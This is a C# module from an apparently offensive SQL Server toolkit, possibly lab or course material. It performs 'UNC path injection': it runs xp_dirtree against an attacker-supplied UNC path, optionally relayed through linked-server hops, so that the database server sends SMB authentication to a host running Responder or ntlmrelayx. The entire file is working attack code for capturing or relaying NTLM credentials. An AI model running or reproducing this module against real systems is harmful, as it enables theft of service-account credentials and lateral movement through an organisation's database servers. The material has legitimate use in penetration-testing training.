using System;

namespace SharpMSSQL.Modules
{
    /// <summary>
    /// 17.1.3 — UNC Path Injection
    ///
    /// 無 chain:直接在本機 SQL 跑 xp_dirtree
    /// 有 chain:透過 EXEC(...) AT 把 xp_dirtree 推到 chain 最深的那台 SQL server
    /// </summary>
    public static class XpDirtreeModule
    {
        public static void Run(SqlSession s, string uncPath)
        {
            if (string.IsNullOrWhiteSpace(uncPath))
            {
                s.Sink.Error("xp_dirtree requires a UNC path (e.g. \\\\IP\\test)");
                return;
            }

            string escaped = uncPath.Replace("'", "''");
            string inner = "EXEC master..xp_dirtree '" + escaped + "';";
            string wrapped = s.WrapExec(inner);

            s.Sink.Info("[*] Sending: " + wrapped);
            s.Sink.Info("[*] SMB auth will originate from: " + (s.HasChain ? s.ChainHops[s.ChainHops.Count - 1] : s.Server));
            s.Sink.Info("[*] Now check Responder / ntlmrelayx output on Kali");

            try
            {
                s.ExecChained(inner);
                s.Sink.Info("[+] Done");
            }
            catch (Exception e)
            {
                // SMB auth typically fires before xp_dirtree enumerates
                s.Sink.Error("[!] xp_dirtree error (SMB auth may have already fired): " + e.Message);
            }
        }
    }
}
